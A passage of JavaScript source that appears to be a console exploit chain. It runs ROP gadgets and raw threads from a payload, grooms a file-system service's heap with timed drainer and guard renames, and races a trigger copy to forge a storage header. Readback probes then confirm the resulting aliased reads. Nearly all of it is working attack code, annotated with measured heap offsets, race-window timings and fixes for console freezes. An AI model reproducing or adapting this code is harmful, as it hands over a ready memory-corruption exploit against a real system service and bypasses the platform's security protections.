    const triggerSends = triggerSteps
        .map((step, index) => (step.fn === IPC_SEND_DISPATCHER ? index : -1))
        .filter(index => index >= 0);
    const triggerHandles = triggerSends.map(() => triggerHandle);

    /* The last two sends are the counter reads, and they go on the direct session. */
    triggerHandles[triggerHandles.length - 2] = readerSession;
    triggerHandles[triggerHandles.length - 1] = readerSession;

    const trigger = makeWaveWorker(triggerSteps, triggerSends,
                                   waveScheduling(scheduling, TRIGGER_PRIORITY));

    /*
     * Per-send transport codes for the sweep log. The copy sends are every send but the
     * last two, which are the accounting reads. The frame stores each send's return value,
     * so reading them after the join shows exactly which requests reached the service.
     */
    trigger.copySendIndexes = triggerSends.slice(0, -2);
    trigger.accountingSendIndexes = triggerSends.slice(-2);

    return {ok: true, signal, guards, drainers, commit, commitHandle, commitPacket, commitFile,
        commitWritePacket, mountObjId: mount.objId, pad, padPacket,
        mountHandle: mount.handle,
        trigger, triggerHandle, triggerPacket, accounting, dirtyWrites: 0,
        candidate, scheduling, triggerSource, triggerHeaderTemplate, triggerHeaderBytes,
        triggerHandles, waveFillPaths, armCommit, armCommitMs, parkedBuf, writeReplies,
        fillPacket: allocPage(0x2000), fillPath: allocPage(0x1000),
        readbackHandles: [candidate],
        gate: freeOffset > 0, freeOffset,
        readbackBufs: [allocPage(0x100), allocPage(0x100)],
        waitBuf: allocPage(0x20)};
}

/*
 * How many guard handlers were still in flight when the reader sampled. A completion byte is
 * set after its send returns, so an unset byte means the request is still parked in the
 * server, which is the state the dose needs.
 */

/*
 * How long to wait for an attempt's threads to leave their chains before the next attempt
 * reuses their frames. The chains are short (a wait, a send, a tick), so anything close to this
 * means the join failed and the frame must not be reused.
 */
const JOIN_TIMEOUT_NS = 200000000n;

/* Open every gate an attempt might be parked on, so its threads can run their chains to the end. */
function openWaveGates(signal) {
    for (const gate of [GATE_COMMIT_RELEASE, GATE_DRAINER_RELEASE, GATE_GROUP_RELEASED,
        GATE_PAD_RELEASE]) {
        call_rop(F_SignalToAddress, signal + BigInt(gate), 1n, 0n, 0x7FFFFFFFn);
    }
}

/*
 * Wait for each launched raw thread to exit. There is no other join in this file: a worker owns
 * a frame page and a 64 KiB stack page, both reused by the next attempt's GADGET_MEMCPY and
 * memset. Clobbering them under a live thread sends it into a rewritten instruction stream,
 * which is what a console freeze looks like from here. Every reuse must be preceded by this.
 */
function joinWaveWorkers(workers, timeoutNs) {
    let joined = 0;
    let stuck = 0;

    for (const worker of workers) {
        if (!worker || !worker.handle) {
            continue;
        }

        if (waitRawThread(worker.handle, timeoutNs)) {
            joined++;
        } else {
            stuck++;
        }
    }

    return {joined: joined, stuck: stuck};
}

/*
 * How many of the given slots have been marked by their worker. Same synchronous poll as
 * `waitForWaveGate`, but over a list, and it returns the count reached instead of a slice
 * number: the caller decides whether a short count aborts the attempt.
 */
function countParked(slots) {
    let parked = 0;

    for (const address of slots) {
        if (Number(read8(address)) & 0xff) {
            parked++;
        }
    }

    return parked;
}

/* Poll a worker's flag from the payload thread, synchronously: the game loop stays out. */
function waitForWaveGate(address) {
    for (let slice = 0; slice < WAVE_SLICES; slice++) {
        if (Number(read8(address)) & 0xff) {
            return slice + 1;
        }

        call_rop(F_Sleep, WAVE_SLICE_NS);
    }

    return 0;
}


/*
 * The gate the fork checks before it fires: a dip of two guards means both handlers were in
 * the window together, one guard means they serialised and the page is not framed the way the
 * shot needs. `open-late` is the same dip read after the first handler returned: the low-water
 * still proves the overlap, only the live witness is gone. `carve-only` is a window that paid
 * for a whole class-42 page instead of chunks, so the dose itself is not in the reading.
 */


/*
 * The verdict the worker acts on. Both accounting samples must land inside a band around the
 * four-chunk charge, because the request itself leaves between 0x70 and 0xD0 behind and that
 * transient moves between the two reads. The band stops well short of a three-chunk dose
 * (0x990) and of a page carve, so a wrong window still rejects.
 */
/* Whether the trigger reached its send, and whether it came back. */
function triggerTelemetry(prepared) {
    const started = Number(read8(prepared.signal + BigInt(START_TRIGGER))) & 0xff;
    const done = Number(read8(prepared.signal + BigInt(DONE_TRIGGER))) & 0xff;

    return "started=" + started + " done=" + done;
}

function describeWaveReply(packet) {
    const reply = cmifReply(packet);

    return hex(Number(reply.result) >>> 0);
}

/*
 * How long a worker's send held, as raw ticks and microseconds, read back from the two
 * samples in its frame. A step that never ran still holds the sentinel: "never".
 */
function frameHold(worker, beforeIndex, afterIndex) {
    const before = readFrameResult(worker.frame, beforeIndex);
    const after = readFrameResult(worker.frame, afterIndex);

    if (!(before > 0n) || !(after > before)) {
        return "never";
    }

    const ticks = after - before;

    return ticks.toString() + "t/" + Math.round(ticksToUs(ticks)) + "us";
}

/*
 * The first four words of a packet. Read after a wave, they are either a reply header or
 * whatever the server left behind, which is the difference between a rejected request and one
 * that never reached an object.
 */
function packetHead(packet) {
    return [0, 4, 8, 12]
        .map(offset => hex(Number(read32(packet + BigInt(offset))) >>> 0))
        .join(",");
}

/*
 * The byte a read leaves behind when it transfers nothing. The two read paths prime their
 * buffer with it, so a storage that answers result 0 without filling the buffer reads as a
 * failed read instead of handing the prime back as content: without that, a dead storage and
 * an untouched cache entry both read `original`, and the sweep cannot tell them apart.
 */
const READBACK_PRIME = 0xA5;

function isUntouchedRead(buffer) {
    for (let index = 0; index < READBACK_BYTES; index++) {
        if ((Number(read8(buffer + BigInt(index))) & 0xff) !== READBACK_PRIME) {
            return false;
        }
    }

    return true;
}

/*
 * 16 bytes read through an opened storage, as hex. A read allocates one 0x4000 block in the FS
 * heap and frees it, so both offsets are read together and the wave's baseline is taken after
 * them: the transient must not sit in the window the guards are measured in.
 */
function readStorageHex(handle, offset, buffer) {
    call_rop(GADGET_MEMSET, buffer, BigInt(READBACK_PRIME), BigInt(READBACK_BYTES));
    const read = ipcStorageRead(handle, offset, READBACK_BYTES, buffer);

    if (read.error !== 0) {
        return null;
    }

    if (isUntouchedRead(buffer)) {
        return null;
    }

    let text = "";

    for (let index = 0; index < READBACK_BYTES; index++) {
        text += (Number(read8(buffer + BigInt(index))) & 0xff).toString(16).padStart(2, "0");
    }

    return text;
}

/*
 * IStorage::Read (cmd 0) through the arena's domain table: the same request the session form
 * sends, boxed in a domain header the way openDomainCommand boxes its opens, with the receive
 * buffer as the request's single B descriptor. The wave's readback targets only exist as domain
 * objects, so this is the only road to their content.
 */
function buildDomainReadPacket(packet, objectId, offset, size, outputBuf) {
    /*
     * The two size fields follow src/core/ipc/domain.js sendDomainCmd: the domain header's
     * high half at +0x20 carries 16 + inputBytes (0x20 for the Read's offset and size), and
     * word1 carries 12 + inputWords (16 for four input words). The first build declared no
     * input at all, so the service truncated the command after its header and every target
     * read answered null (target0=null/null, measured 2026-12-08).
     */
    prepPacket(packet, (4 | (1 << 24)) >>> 0, 16, [
        [32, 1], [34, 0x20], [36, objectId],
        [48, CMIF_MAGIC], [56, 0]
    ]);

    /* B descriptor, 3 words at +8: size, addr_low, flags|addr_high. */
    write32(packet + 8n, BigInt(size));
    write32(packet + 12n, BigInt(Number(outputBuf & 0xFFFFFFFFn)));
    write32(packet + 16n, BigInt(((1 |
        (Number((outputBuf >> 36n) & 7n) << 2) |
        (Number((outputBuf >> 32n) & 15n) << 28)) >>> 0)));
    write64(packet + 64n, BigInt(offset));
    write64(packet + 72n, BigInt(size));
}

/* Read one storage through the domain wire; null when any stage fails, like readStorageHex. */
function readDomainStorageHex(session, objectId, offset, buffer) {
    const packet = allocPage(0x2000);

    call_rop(GADGET_MEMSET, buffer, BigInt(READBACK_PRIME), BigInt(READBACK_BYTES));
    buildDomainReadPacket(packet, objectId, offset, READBACK_BYTES, buffer);
    const transport = Number(sendIPC(session, packet)) >>> 0;

    if (transport !== 0) {
        return null;
    }

    const magic = Number(read32(packet + BigInt(DOMAIN_BOX))) >>> 0;

    if (magic !== SFCO_MAGIC) {
        return null;
    }

    const result = Number(read32(packet + BigInt(DOMAIN_RESULT))) >>> 0;

    if (result !== 0) {
        return null;
    }

    if (isUntouchedRead(buffer)) {
        return null;
    }

    let text = "";

    for (let index = 0; index < READBACK_BYTES; index++) {
        text += (Number(read8(buffer + BigInt(index))) & 0xff).toString(16).padStart(2, "0");
    }

    return text;
}

/*
 * The fan-out measurement. One control read serves every candidate: they are the same content
 * storage, so offset 0 is the same block, and ALIAS-40 measured the pair identical across
 * storages and boots. The alias read is per candidate, because that is the read the forged
 * header flips, and only the candidate that owns the aimed chunk sees it change. A session
 * handle (entry.session 0) goes through the plain form, like the single-entry path did.
 */
function measureReadbackFanout(entries, buffers) {
    const control = entries[0].session === 0
        ? readStorageHex(entries[0].object, 0, buffers[0])
        : readDomainStorageHex(entries[0].session, entries[0].object, 0, buffers[0]);

    return entries.map(entry => ({
        control: control,
        alias: entry.session === 0
            ? readStorageHex(entry.object, ALIAS_OFFSET, buffers[1])
            : readDomainStorageHex(entry.session, entry.object, ALIAS_OFFSET, buffers[1])
    }));
}

/*
 * The alias signature: the forged entry makes offset 0x1400000 resolve to the first data
 * block, so the alias read comes back equal to the offset-0 read while it differed before.
 * `original` means the read is unchanged, which is what a short dose produces.
 */
function classifyReadback(before, after) {
    if (!before || !after || !before.control || !after.control) {
        return "unreadable";
    }

    if (after.alias === after.control && before.alias !== before.control) {
        return "aliased";
    }

    if (after.alias === before.alias) {
        return "original";
    }

    return "changed";
}

/*
 * Release P and only P, then run the wave on the hole it leaves. The block is the whole slab
 * of the page the aim is built on -- the 127 children and the permanent -- so closing it makes
 * P the one page a bottom-first carve can take. The fine burst and the parking pages stay
 * open until cleanup: their pages sit below the frontier, and freeing them here would hand the
 * path class lower pages to carve instead of P. The return is deferred to a page-demanding
 * allocation, so the counter is read before, after the yields that let the game's own traffic
 * apply the free, and after the kick.
 */
async function runPlacementWave({readerSession, packet, arena, block, prepared}) {
    /*
     * The readback baseline comes first, then a sample that absorbs the read's transient, so
     * `before` is taken on a quiet heap.
     */
    /*
     * One victim, two reads: the first span whose open charged pages is the block at
     * P + 0x1000, so reading it before and after each attempt is the whole verdict. The
     * drains stay out of the set -- they are the recycled blocks the loop pulled out of the
     * class inventory, sitting wherever the game had left them, far from the landing zone.
     * Reading more storages per attempt cost the sweep its heap: each read pins a block the
     * previous attempt's flush had released, and twenty-two reads an attempt drained the
     * ~1 MiB the wave leaves free until the service died mid-sweep (measured 2026-12-08).
     */
    const readbackEntries = prepared ? prepared.readbackVictims || [] : [];
    const readbackBefore = readbackEntries.length > 0
        ? measureReadbackFanout(readbackEntries, prepared.readbackBufs)
        : null;

    if (readbackBefore) {
        sampleFree(readerSession, packet);
    }

    note("Reading the victim before the wave: victim=" +
        (readbackBefore
            ? String(readbackBefore[0].control) + "/" + String(readbackBefore[0].alias) : "?") +
        " drains=" + (prepared ? prepared.readbackDrains || 0 : 0));

    const before = sampleFree(readerSession, packet);


    /*
     * Fill the path scratch slab before the release. Opening a file runs the same 0x301
     * normaliser a rename does, so these six opens take the chunks still free in the existing
     * class-42 slab; the two guard renames then have to carve, and the trigger's scratch
     * becomes the fifth chunk of a page. With the fill after the kick the run died there, so
     * it keeps the order that already produced the page-plus-four-chunks dose once.
     */
    /*
     * The release's readings stay single samples on purpose. A settle between the kick and the
     * guards would sit inside the wave's own window, and two polls of 20 ms are a couple of the
     * faucet's chunks on the head the release exists to own. The bracket is banded instead
     * (0xD00..0x1100 around one page), and the adjacency verdict reads it as such.
     */
    const beforeRelease = sampleFree(readerSession, packet);

    /*
     * P's slab only, permanent included: the one page the wave is built to frame. The parking
     * pages and the fine burst are not closed here -- they go back at cleanup -- because their
     * pages sit below the frontier, and the full close was measured handing the pool about
     * 0xcb20 (close=0x4c60 kick=0x7fe0, 2026-12-07): thirteen pages, of which any could steal
     * the carve P needs to take.
     *
     * The old "closing the block alone returns nothing" reading was deferred, not absent: a
     * page comes back on the next page-demanding allocation, and the kick of that era served
     * its chunk from the class-2 freelist the 6a release had left, so it never asked for a
     * page. The waits below are what apply the return, through the game's own traffic.
     */
    const closeFailures = closeChildren(arena.session, block, packet);

    let releaseControl = null;
    let released = null;
    let releaseApplied = !ADAPTIVE_RELEASE_KICK;

    if (ADAPTIVE_RELEASE_KICK) {
        /*
         * Apply the return ourselves. The page left its slab at the close (ALLOC-20) and
         * waits parked for the next page-demanding allocation (ALLOC-14), and ours qualify
         * as well as the game's. Small bursts with one counter read between them; the
         * page's signature is a rise the held chunks cannot mask. Closing the burst parks
         * the page again, which is the kick's own role, and the guards' scratch carve then
         * takes it as before.
         */
        releaseControl = sampleFree(readerSession, packet);

        let applyObjects = [];
        let applySession = arena.session;

        for (let opened = 0; opened < RELEASE_APPLY_MAX_OPENS; opened += RELEASE_APPLY_BURST) {
            const burst = openBurst(arena, packet, RELEASE_APPLY_BURST);

            if (!burst.ok) {
                note("Applying the release: the burst failed (" + burst.detail + ")");
                break;
            }

            applySession = burst.session;
            applyObjects = applyObjects.concat(burst.objects);
            released = sampleFree(readerSession, packet);

            if (released.ok && releaseControl.ok &&
                released.free - releaseControl.free >= RELEASE_APPLY_JUMP_BYTES) {
                releaseApplied = true;
                break;
            }
        }

        note("Applying the release: applied=" + (releaseApplied ? "yes" : "no") +
            " opens=" + applyObjects.length +
            " back=" + (released && released.ok && releaseControl.ok ?
            signedHex(released.free - releaseControl.free) : "?"));

        closeChildren(applySession, applyObjects, packet);
    } else {
        /*
         * Let the close land. A thread sleep does not do it -- the free is applied when the
         * game's own file system traffic resumes -- so this yields instead, then repeats
         * the same wait with nothing closed to measure what the game churn does on its own.
         */
        await waitMs(RELEASE_SETTLE_MS);

        releaseControl = sampleFree(readerSession, packet);

        await waitMs(RELEASE_CONTROL_MS);
        released = sampleFree(readerSession, packet);
    }

    const kick = openBurst(arena, packet, 1);
    const base = sampleFree(readerSession, packet);

    /*
     * The kick takes the page the block released, and has to give it back: the allocator only
     * returns a page once it is asked for and empty, so closing the 128 chunks alone changes
     * nothing. Left open, the kick keeps that page as a class-2 object and the guards' rename
     * scratch carves somewhere else entirely -- which is exactly what the dose showed, 0xCC0
     * at every run whatever the geometry. Closed here, the page is free again when the first
     * rename asks for its 0x301 scratch, and the scratch slab is the thing that takes it.
     */
    if (kick.ok && kick.objects.length > 0) {
        closeChildren(kick.session, kick.objects, packet);
    }

    if (ADAPTIVE_RELEASE_KICK && !releaseApplied) {
        /*
         * The gate: the block's page never came back, so the guards' scratch would carve
         * some other page and the trigger's header would land nowhere the aim assumes. A
         * closed gate is a refused shot, not a miss; the skipped-wave contract carries the
         * last sample back and the cleanup closes the burst's objects above.
         */
        note("The release gate stayed closed: no page came back within " +
             RELEASE_APPLY_MAX_OPENS + " opens, the wave is skipped");

        return {kick: {ok: false, objects: []}, last: released && released.ok ? released : base};
    }


    if (!before.ok || !beforeRelease.ok || !released.ok || !base.ok) {
        const failed = [before, beforeRelease, released, base].find(sample => !sample.ok);

        note("Reading the counters failed (" + failed.stage + ": " + failed.detail + ")");
        return {kick, last: base};
    }

    const closeBytes = beforeRelease.ok && released.ok
        ? released.free - beforeRelease.free : 0;

    /*
     * The two readings the adjacency verdict needs, kept apart: `churnBytes` is what moved
     * between the close and the guards on its own, `applyBytes` is the page the apply burst
     * materialised. Only the second one is the release's page.
     */
    const churnBytes = beforeRelease.ok && releaseControl.ok
        ? releaseControl.free - beforeRelease.free : null;
    const applyBytes = releaseControl.ok && released.ok
        ? released.free - releaseControl.free : null;

    const kickBytes = base.free - released.free;
    const kickLabel = kick.ok ? kick.objects.length : 0;

    if (!prepared) {
        note("Releasing the page block: close=" + signedHex(closeBytes) +
            " kick=" + signedHex(kickBytes) + " chunks=" + block.length +
            " closes=" + closeFailures + "/" + block.length + " (wave skipped)");

        return {kick, last: base};
    }

    const guards = prepared.guards;
    /*
     * Every guard, however many the wave was armed with. Hard-coding two of them created the
     * remaining workers and never launched or joined them, which is not something the join loop
     * can recover from.
     */
    /*
     * The two guards that were not cloned at arm time take their clone here. What those clones
     * cost is sampled around them: they are the only allocation this probe makes between the
     * construction and the window, and a carved page here would move the slab the guards are
     * meant to find.
     */
    const beforeClones = sampleFree(readerSession, packet);

    for (const guard of prepared.guards) {
        if (guard.handle === 1) {
            guard.handle = cloneObject(prepared.mountHandle, prepared.mountObjId);
        }
    }

    for (const drainer of prepared.drainers) {
        if (drainer.handle === 1) {
            drainer.handle = cloneObject(prepared.mountHandle, prepared.mountObjId);
        }
    }

    const afterClones = sampleFree(readerSession, packet);
    const cloneCost = beforeClones.ok && afterClones.ok
        ? afterClones.free - beforeClones.free : 0;

    const waveGuards = prepared.guards.filter(guard => guard.handle !== 0);

    /*
     * The pad stays armed but is not launched while the drainers are: the drainers already
     * spend the free list the pad was there to spend, and a sixth handler would only compete
     * with them for the service's workers.
     */
    const padHandle = prepared.pad && !USE_DRAINERS
        ? cloneObject(prepared.mountHandle, prepared.mountObjId) : 0;

    prepared.padHandle = padHandle;
    note("Launching the wave: guards=" + waveGuards.length +
        " drainers=" + prepared.drainers.length +
        " after-fill=" + hex(beforeRelease.ok ? beforeRelease.free : 0) +
        " wait=" + hex(releaseControl.ok ? releaseControl.free : 0) +
        " churn=" + (churnBytes === null ? "?" : signedHex(churnBytes)) +
        " base=" + hex(base.free) + " release=" + signedHex(closeBytes) +
        " apply=" + (applyBytes === null ? "?" : signedHex(applyBytes)) +
        " kick=" + signedHex(kickBytes) + " clones=" + signedHex(cloneCost));

    /*
     * The ascending sweep: the free list cannot be read over IPC, so the wave absorbs it one
     * chunk at a time, starting at f = 0. The order carries more weight than the range. The release
     * returns page P to the buddy's one-page list, and the first attempt's guards are the ones
     * that carve it: every later attempt carves whatever its predecessor freed, so only the
     * first attempt owns the geometry the aim assumes. Starting at 0 gives that attempt to the
     * f the fork's own shape requires (WAVE-23), and a miss there means the free list outlasted
     * the drainers, which is the direction the walk moves. Each f gets two attempts: the second
     * is the differential, not a second chance, and it says whether the first gave the heap
     * back. No re-arm of P between them, so the next composition is measured on the heap the
     * previous one left, and a retry at a given f is a whole boot.
     */
    let lastAttempt = null;
    /* The previous attempt's raw threads, so the next one can join them before it reuses their
     * frame and stack pages. Without this the only guarantee was a comment. */
    let lastLaunched = [];

    let retriesLeft = SWEEP_PARKING_RETRIES;

    /*
     * How many attempts carried a proven adjacency, and which premise the others failed. The
     * verdict is observational: it labels the attempt and never changes the sweep's decision.
     * A miss under a proven verdict is the reading that matters, because it means the copy
     * landed where the geometry says and the victim's slab was not above the released page.
     */
    const geometryTally = {proven: 0, unread: 0, refused: {}};

    for (let step = 0; step < (SWEEP_MAX_F + 1) * SWEEP_ATTEMPTS_PER_F; step++) {
        const fTry = Math.floor(step / SWEEP_ATTEMPTS_PER_F);
        const repeat = step % SWEEP_ATTEMPTS_PER_F;
        /*
         * The first attempt's long drainer: it absorbs the class-42 head slab's two free
         * chunks that the inert fill never took, so the guards' four chunks carve the page.
         * The drainer is the f stock, not the page's dose: the plan carries its chunks and the
         * dose ceiling widens by them, while the aim still assumes the guards' four.
         */
        const firstAttempt = step === 0;
        let preDrain = 0;

        if (firstAttempt && FIRST_ATTEMPT_DRAINER) {
            preDrain = DRAIN_CHUNKS_PER_LONG;
        }

        const plan = planDrainComposition(fTry + preDrain);

        if (!plan.ok) {
            continue;
        }

        /*
         * The phase notes below cost nothing: no allocation, no IPC, no counter read. A read
         * would pin a block (~7 KB) until the next flush, and twenty-two of them once drained the
         * wave's own megabyte and killed the service mid-sweep -- so the instrument has to
         * locate the death first, and only then pay for a reading where the state matters.
         */
        note("Sweeping the grid: f=" + fTry + " repeat=" + repeat +
            (preDrain > 0 ? " predrain=" + preDrain : "") + " composing");
        const attemptDrainers = selectDrainers(prepared.drainers, plan);
        const expectedDrainers = plan.longDrainers + plan.shortDrainers;

        if (attemptDrainers.length !== expectedDrainers) {
            note("Composing the sweep: f=" + fTry + " armed=" + attemptDrainers.length +
                "/" + expectedDrainers + " action=abort");
            break;
        }

        if (lastAttempt) {
            /*
             * Join the previous attempt's threads before anything reuses their pages. This is
             * the step the comment below used to assert without doing: a guard still in flight
             * when the next attempt restored the same frame and memset the same 64 KiB stack
             * sent it into a rewritten instruction stream, which is a console freeze. Measured
             * 2026-12-11: run 2 read `f=1 guards=2/2 done=g0:0,g1:0` and died at `f=2`, while
             * run 1 with the same shape at `f=3` survived because those guards had finished.
             * A thread that will not join ends the sweep: no later f can be committed safely.
             */
            const previous = joinWaveWorkers(lastLaunched, JOIN_TIMEOUT_NS);

            if (previous.stuck > 0) {
                note("Sweeping the grid: previous attempt joined=" + previous.joined +
                    " stuck=" + previous.stuck + " action=abort, a thread outlived its attempt");
                break;
            }

            /*
             * Clear every gate and completion byte left by the previous attempt. Its workers
             * are joined by now, so no waiter can be rearmed by the reset.
             */
            call_rop(GADGET_MEMSET, prepared.signal, 0n, 0x1000n);

            /*
             * Every packet the previous attempt sent carries its reply where its request
             * should be, so each one is malformed now. The commit's writes and the trigger's
             * copy requests restore from their tables inside the frame; the packets this wave
             * sends once per attempt -- cmd 10, the renames, the counter reads -- are rebuilt
             * here instead, payload-side stores only. Without this the renames die at the
             * transport, mark themselves done at once and read as unparked (parked=0/x on
             * every attempt after the first, measured 2026-12-08), and the charges freeze on
             * the first attempt's replies.
             */
            buildCommitPacket(prepared.commitPacket);
            prepared.guards.forEach(guard =>
                buildGuardPacket(guard.packet, guard.source, guard.destination));
            prepared.drainers.forEach(drainer =>
                buildGuardPacket(drainer.packet, drainer.source, drainer.destination,
                                 drainer.sourceBytes, drainer.destinationBytes));
            prepared.accounting.forEach(buffer => buildCounterPacket(buffer));

            /*
             * The path buffer's header region carries the previous attempt's segment NULs.
             * The first segment copies past them and an embedded NUL would truncate its copy
             * short of the array, so the armed header -- 0x42 at every zero position -- comes
             * back before the trigger rewrites the NULs one segment at a time.
             */
            call_rop(GADGET_MEMCPY, prepared.triggerSource + BigInt(TRIGGER_AIM),
                     prepared.triggerHeaderTemplate, BigInt(prepared.triggerHeaderBytes));
            /*
             * A refused attempt blanked the path's head so the kernel would refuse the copy;
             * the `/` of the `/..\` prefix comes back here, one write, before anything arms
             * the next shot.
             */
            write8(prepared.triggerSource, 0x2Fn);
        }

        /*
         * The trigger overwrites these bytes after its copy. Anything other than a copied
         * zero means the snapshot never ran, so a byte not parked is distinct from no byte.
         */
        call_rop(GADGET_MEMSET, prepared.parkedBuf, 0xffn, 8n);

        /* The attempt's own heap level, before its frame and again after it joins: the pair is
         * the per-attempt differential the repeat compares. */
        const attemptStart = sampleFree(readerSession, packet);

        const launched = [
            prepared.commit
                ? launchWaveWorker(prepared.commit, prepared.commit.sendHandles, "commit") : null,
            ...attemptDrainers.map(drainer =>
                launchWaveWorker(drainer.worker, drainer.handle, "drainer" + drainer.index)),
            ...waveGuards.map(guard =>
                launchWaveWorker(guard.worker, guard.handle, "guard" + guard.index)),
            launchWaveWorker(prepared.trigger, prepared.triggerHandles, "trigger")
        ];
        const active = launched.filter(worker => worker !== null);
        lastLaunched = active;

        /*
         * Wait for every drainer and guard to report that it reached its gate, rather than
         * assuming WAVE_SETTLE_NS covered the thread start-up. A worker that never got there is
         * not a slow worker: opening its gate changes nothing, the attempt has no reply to wait
         * for, and the console freezes on that wait (WAVE-31). The sleep stays after the check
         * so the only variable this change moves is the proof of state.
         */
        const parkedSlots = [
            ...attemptDrainers.map(drainer => drainer.parked),
            ...waveGuards.map(guard => guard.parked)
        ];
        let parkedAtGate = countParked(parkedSlots);

        for (let wait = 0; wait < WAVE_SLICES && parkedAtGate < parkedSlots.length; wait++) {
            call_rop(F_Sleep, WAVE_SLICE_NS);
            parkedAtGate = countParked(parkedSlots);
        }

        if (parkedAtGate < parkedSlots.length) {
            note("Sweeping the grid: f=" + fTry + " parked at gate=" + parkedAtGate +
                "/" + parkedSlots.length + " action=skip, a handler never reached its gate");
            continue;
        }

        /* Let every worker reach its gate before the signal, as the production wave does. */
        call_rop(F_Sleep, WAVE_SETTLE_NS);
        let commitLaunched = 0;

        if (prepared.commit) {
            /*
             * The commit worker signals its launch before its first write, so this wait puts
             * the release lead inside the write sequence: the renames arrive while the 56
             * writes still hold the save-wide mutex one block at a time.
             */
            call_rop(F_SignalToAddress,
                     prepared.signal + BigInt(GATE_COMMIT_RELEASE), 1n, 0n, 0x7FFFFFFFn);

            commitLaunched = waitForWaveGate(prepared.signal + BigInt(GATE_COMMIT_LAUNCHED));
            note("Sweeping the grid: f=" + fTry + " commit launched=" + commitLaunched);
        }

        call_rop(F_Sleep, RELEASE_LEAD_NS);

        /*
         * The drainers go first, one 50 us step apart, and the guards are released only once
         * every launched drainer has handed its rename to the service. The commit's hold keeps
         * both groups parked until the trigger copies.
         */
        let drainersLaunched = 0;
        let drainAttempts = 0;

        if (attemptDrainers.length > 0) {
            call_rop(F_SignalToAddress,
                     prepared.signal + BigInt(GATE_DRAINER_RELEASE), 1n, 0n, 0x7FFFFFFFn);

            for (; drainAttempts < FIRE_POLL_SLICES; drainAttempts++) {
                drainersLaunched = attemptDrainers.filter(drainer =>
                    (Number(read8(drainer.launched)) & 0xff) !== 0).length;

                if (drainersLaunched === attemptDrainers.length) {
                    break;
                }

                /*
                 * Re-signal every slice. F_WaitForAddress is an *event* wait -- it returns when
                 * the address changes, not when it already holds the value, as the FIRE_GATE
                 * comment records from the 2026-12-07 measurement. A worker that registers after
                 * the single signal therefore waits out its full 5 s timeout, and every later
                 * reuse of its frame and stack page then runs under a live thread. One signal is
                 * a race; a pulse per slice is not.
                 */
                call_rop(F_SignalToAddress,
                         prepared.signal + BigInt(GATE_DRAINER_RELEASE), 1n, 0n, 0x7FFFFFFFn);
                call_rop(F_Sleep, FIRE_POLL_NS);
            }
        }

        note("Sweeping the grid: f=" + fTry + " drainers launched=" + drainersLaunched +
            "/" + attemptDrainers.length + " polls=" + drainAttempts);

        /*
         * A short launch cannot be allowed to run. The 2026-12-11 08:40 freeze landed exactly
         * here: `f=1` read `drainers launched=0/1 polls=100`, the sweep went on with a worker
         * that had never signalled, and the console froze before the attempt's own line. Every
         * worker this attempt armed is still parked on its gate, so the attempt has no reply to
         * wait for and no composition left to measure. The top of the next iteration resets the
         * signal page, which releases whatever this attempt armed.
         */
        if (drainersLaunched < attemptDrainers.length) {
            /*
             * The chain is parked -> wait -> sleep -> started -> launched -> send. Reading the
             * three bytes at the point of failure splits it in two: parked only means the thread
             * ran its first instruction, started means the wait returned and the failure is the
             * sleep, and nothing past parked with 760 ms of pulsing means the wait itself never
             * released. These are read8 calls on our own signal page, so the reading costs the
             * heap nothing.
             */
            note("Sweeping the grid: f=" + fTry + " launched=" + drainersLaunched +
                "/" + attemptDrainers.length + " action=skip, a worker never armed; parked=" +
                attemptDrainers.map(drainer => Number(read8(drainer.parked)) & 0xff).join(",") +
                " started=" + attemptDrainers.map(drainer =>
                Number(read8(prepared.signal + BigInt(DRAIN_START_BASE + drainer.index * 8))) & 0xff)
                .join(",") +
                " done=" + attemptDrainers.map(drainer => Number(read8(drainer.done)) & 0xff).join(",") +
                " idx=" + attemptDrainers.map(drainer => drainer.index).join(",") +
                " launchedAddr=" + attemptDrainers.map(drainer =>
                hex(GATE_DRAINER_LAUNCHED_BASE + drainer.index * 8)).join(",") +
                " page=" + [GATE_DRAINER_RELEASE, GATE_GROUP_RELEASED, GATE_COMMIT_RELEASE,
                START_GUARD_BASE, GATE_GUARD_LAUNCHED_BASE, DRAIN_START_BASE, DRAIN_DONE_BASE,
                GATE_DRAINER_LAUNCHED_BASE, GATE_PARKED_BASE].map(offset =>
                hex(offset) + ":" + (Number(read8(prepared.signal + BigInt(offset))) & 0xff)).join(" "));

            /*
             * The attempt is abandoned, but its threads are not: the one that never armed is
             * still inside its wait, and the guards are parked on a gate that was never opened.
             * They own the frame and stack pages the next attempt is about to overwrite, so the
             * gates are opened and the threads joined before anything is reused.
             */
            openWaveGates(prepared.signal);
            const flushed = joinWaveWorkers(active, JOIN_TIMEOUT_NS);
            note("Sweeping the grid: f=" + fTry + " flush joined=" + flushed.joined +
                " stuck=" + flushed.stuck);

            /*
             * A thread that will not leave its chain still owns its frame and stack page, and
             * the next attempt relaunches the same worker objects -- the guards are relaunched
             * every attempt by construction. Overwriting those pages under a live thread is
             * what crashes the console (2026-12-11 08:40 and 08:52 both died one step after a
             * reuse). So a stuck join ends the sweep: the attempt is abandoned, and so is every
             * later f, because none of them can be composed safely.
             */
            if (flushed.stuck > 0) {
                note("Sweeping the grid: f=" + fTry + " action=abort, a thread will not join");
                break;
            }

            continue;
        }

        call_rop(F_SignalToAddress,
                 prepared.signal + BigInt(GATE_GROUP_RELEASED), 1n, 0n, 0x7FFFFFFFn);

        if (prepared.pad && padHandle) {
            call_rop(F_SignalToAddress,
                     prepared.signal + BigInt(GATE_PAD_RELEASE), 1n, 0n, 0x7FFFFFFFn);
            call_rop(F_Sleep, PAD_LEAD_NS);
        }

        /*
         * Fire the instant every guard has been handed to the service -- and only while the
         * window is still open. The launch bytes alone said nothing about the guards'
         * handlers: on half the attempts of the frozen run they had already completed
         * (parked=0/2, STATE-33), so the copy left without a dose and the shot was spent for
         * nothing. The refusal reads what the window itself exposes, payload memory only: a
         * guard's completion byte set means its chunks have already gone back, and the
         * commit's completion byte set means the save mutex is no longer held to park anyone.
         * Refused attempts do not fire: the path's head is blanked first, so the kernel
         * refuses the empty path before it allocates, the trigger worker completes for a
         * clean join, and the sweep's decision logic treats the attempt as a miss. The
         * window between this check and the trigger's own sample is the signal latency, not
         * the whole choreography; the post-attempt witness still audits what fired.
         */
        let fireLaunched = 0;
        let fireAttempts = 0;
        let fireReason = "";

        for (; fireAttempts < FIRE_POLL_SLICES; fireAttempts++) {
            fireLaunched = countLaunched(prepared.signal, GATE_GUARD_LAUNCHED_BASE,
                                         WAVE_GUARDS);

            if (fireLaunched === WAVE_GUARDS) {
